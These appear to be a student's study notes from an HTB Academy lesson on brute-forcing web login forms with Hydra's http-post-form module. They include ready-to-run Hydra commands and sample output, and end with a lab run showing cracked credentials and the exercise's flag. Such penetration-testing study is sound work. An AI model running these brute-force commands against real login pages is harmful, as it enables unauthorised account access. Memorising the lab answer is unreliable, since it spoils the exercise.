# Login Forms & http-post-form: Study Notes

> Source: HTB Academy, Login Brute Forcing (Login Forms)
> Status: first pass. See the "To Work On" section at the bottom.

---

## 1. Login Forms vs. Basic Auth

- Beyond **Basic HTTP Auth** (prior section), many web apps use **custom login forms** instead.
- Visually diverse, but share **common underlying mechanics** that make them brute-force targets.
- At their core: just **HTML forms** — input fields for username/password + a submit button.

---

## 2. Anatomy of a Login Form

### Example HTML
```html
<form action="/login" method="post">
  <label for="username">Username:</label>
  <input type="text" id="username" name="username"><br><br>
  <label for="password">Password:</label>
  <input type="password" id="password" name="password"><br><br>
  <input type="submit" value="Submit">
</form>
```

### What submission produces (raw HTTP request)
```http
POST /login HTTP/1.1
Host: www.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

username=john&password=secret123
```

### Request breakdown

| Part | Meaning |
|---|---|
| `POST` | Sending data to create/update a resource on the server |
| `/login` | URL endpoint handling the login |
| `Content-Type` | How the body data is encoded (`application/x-www-form-urlencoded` or `multipart/form-data`) |
| `Content-Length` | Size of the request body |
| Body (`username=...&password=...`) | The actual credential key-value pairs |

> Browser may do client-side validation/sanitization (often via JavaScript) before constructing and sending this POST request.

---

## 3. Hydra's `http-post-form` Module

- Purpose-built to automate attacks against login forms.
- Dynamically substitutes **`^USER^`** and **`^PASS^`** placeholders with wordlist values on each POST request.

### General command structure
```bash
hydra [options] target http-post-form "path:params:condition_string"
```

---

## 4. The Condition String (Success vs. Failure)

Hydra needs a way to tell a **failed** login apart from a **successful** one.

| Condition Type | Syntax | How it works |
|---|---|---|
| **Failure condition** (most common) | `F=<string>` | Hydra flags a login as **failed** if the response contains this string (e.g. an error message) |
| **Success condition** | `S=<string or code>` | Hydra flags a login as **successful** if the response contains this string/status code |

### Examples

```bash
# Failure condition: error message present
hydra ... http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid credentials"

# Success condition: HTTP 302 redirect after login
hydra ... http-post-form "/login:user=^USER^&pass=^PASS^:S=302"

# Success condition: specific page content appears
hydra ... http-post-form "/login:user=^USER^&pass=^PASS^:S=Dashboard"
```

**When to use which:**
- Use **`F=`** when there's a clear, consistent failure/error message — this is the most common and reliable approach.
- Use **`S=`** when there's a clear success signal instead (redirect code, "Welcome"/"Dashboard" text, etc.) and no clean failure message.

---

## 5. Reconnaissance: Learning the Form's Structure

Before attacking, you need to know the **exact parameter names** the form uses. Three methods:

### 5.1 Manual Inspection (Browser DevTools → "Inspect")
```html
<form method="POST">
    <h2>Login</h2>
    <label for="username">Username:</label>
    <input type="text" id="username" name="username">
    <label for="password">Password:</label>
    <input type="password" id="password" name="password">
    <input type="submit" value="Login">
</form>
```
Key takeaways for Hydra:
- **Method**: POST
- **Field names**: `username`, `password`

### 5.2 Browser Developer Tools → "Network" Tab
- Submit a sample login with dummy credentials.
- Inspect the actual **POST request** sent: form data, headers, and server response.
- Confirms the **target path** (e.g. `/`) and **parameter names** definitively.

### 5.3 Proxy Interception (Burp Suite / OWASP ZAP)
- For more complex forms.
- Route browser traffic through the proxy, interact with the form.
- Captures and lets you dissect the full POST request: exact parameters and values, including hidden fields.

> **Recon priority order to remember:** try manual inspection first (fast), confirm with DevTools Network tab (ground truth), escalate to a proxy only for complex/dynamic forms (tokens, multi-step auth).

---

## 6. Constructing the `params` String

The `params` string = everything the server expects in the POST body, formatted for Hydra.

### Components
1. **Form parameters**: username/password fields — Hydra substitutes `^USER^` / `^PASS^` here.
2. **Additional/hidden fields**: e.g. CSRF tokens — must be included (static value or dynamic placeholder).
3. **Success/failure condition**: `S=...` or `F=...` as covered above.

### Worked Example

**Discovered facts:**
- Form submits to path `/`
- Username field: `username`
- Password field: `password`
- Failed login shows: `"Invalid credentials"`

**Resulting params string:**
```bash
/:username=^USER^&password=^PASS^:F=Invalid credentials
```

| Segment | Meaning |
|---|---|
| `/` | Submission path |
| `username=^USER^&password=^PASS^` | Form fields with Hydra placeholders |
| `F=Invalid credentials` | Failure condition string |

---

## 7. Full Hands-On Example

### Wordlists used
- Usernames: `top-usernames-shortlist.txt`
- Passwords: `2023-200_most_used_passwords.txt`

### Download wordlists
```bash
curl -s -O https://raw.githubusercontent.com/danielmiessler/SecLists/master/Usernames/top-usernames-shortlist.txt
curl -s -O https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Passwords/Common-Credentials/2023-200_most_used_passwords.txt
```

### Hydra command
```bash
hydra -L top-usernames-shortlist.txt -P 2023-200_most_used_passwords.txt -f IP -s 5000 http-post-form "/:username=^USER^&password=^PASS^:F=Invalid credentials"
```

### Command breakdown

| Part | Meaning |
|---|---|
| `-L top-usernames-shortlist.txt` | File of candidate usernames |
| `-P 2023-200_most_used_passwords.txt` | File of candidate passwords |
| `-f` | Stop after first valid credential pair is found |
| `IP` | Target IP address |
| `-s 5000` | Non-default port (5000) |
| `http-post-form "..."` | The params string described above |

### Example output
```
[DATA] max 16 tasks per 1 server, overall 16 tasks, 3400 login tries (l:17/p:200), ~213 tries per task
[DATA] attacking http-post-form://IP:PORT/:username=^USER^&password=^PASS^:F=Invalid credentials
[5000][http-post-form] host: IP   login: ...   password: ...
[STATUS] attack finished for IP (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

- 17 usernames × 200 passwords = **3,400 total login tries**.
- Hydra stops as soon as it finds a pair that **doesn't** trigger `"Invalid credentials"`.

---

## 8. Connecting to Earlier Sections

- Same `http-post-form` module referenced in the **Hydra** section's service table (web login form example used `S=302`; this one uses `F=Invalid credentials`).
- Same wordlists (`top-usernames-shortlist.txt`, `2023-200_most_used_passwords.txt`) referenced earlier in **Dictionary Attacks**.
- Same `-s PORT` flag used earlier in the **Basic HTTP Authentication** and FTP examples.

---

## 9. Key Terms (Glossary)

- **`application/x-www-form-urlencoded`**: standard encoding for HTML form POST data (`key=value&key2=value2`)
- **`^USER^` / `^PASS^`**: Hydra placeholders substituted with wordlist values per attempt
- **Failure condition (`F=`)**: string Hydra looks for to flag a login attempt as unsuccessful
- **Success condition (`S=`)**: string/status code Hydra looks for to flag a login attempt as successful
- **CSRF token**: hidden form field used to prevent cross-site request forgery; may need to be included/handled in the params string
- **Proxy interception**: routing browser traffic through a tool like Burp Suite/ZAP to inspect/manipulate requests

---

## 10. To Work On

- [ ] Run the full `top-usernames-shortlist.txt` + `2023-200_most_used_passwords.txt` attack against the HTB lab target
- [ ] Practice manual form inspection via DevTools on a test login page (find field names myself)
- [ ] Set up Burp Suite or ZAP as a proxy and capture a login POST request end-to-end
- [ ] Try building a params string for a login form that includes a CSRF/hidden token
- [ ] Compare attack time using `S=` vs `F=` on the same form (if both conditions are identifiable)
- [ ] Review what happens if the failure string also appears on a successful response (false negative risk) — how to avoid it

## 11. My Notes

Question
After successfully brute-forcing, and then logging into the target, what is the full flag you find?

> hydra -L /home/checkmate/Downloads/SecLists/Usernames/top-usernames-shortlist.txt -P /home/checkmate/Downloads/SecLists/Passwords/Common-Credentials/2023-200_most_used_passwords.txt -f -s 42180 154.57.164.71 http-post-form "/:username=^USER^&password=^PASS^:F=Invalid credentials"

[42180][http-post-form] host: 154.57.164.71   login: admin   password: zxcvbnm
answer: HTB{W3b_L0gin_Brut3F0rc3}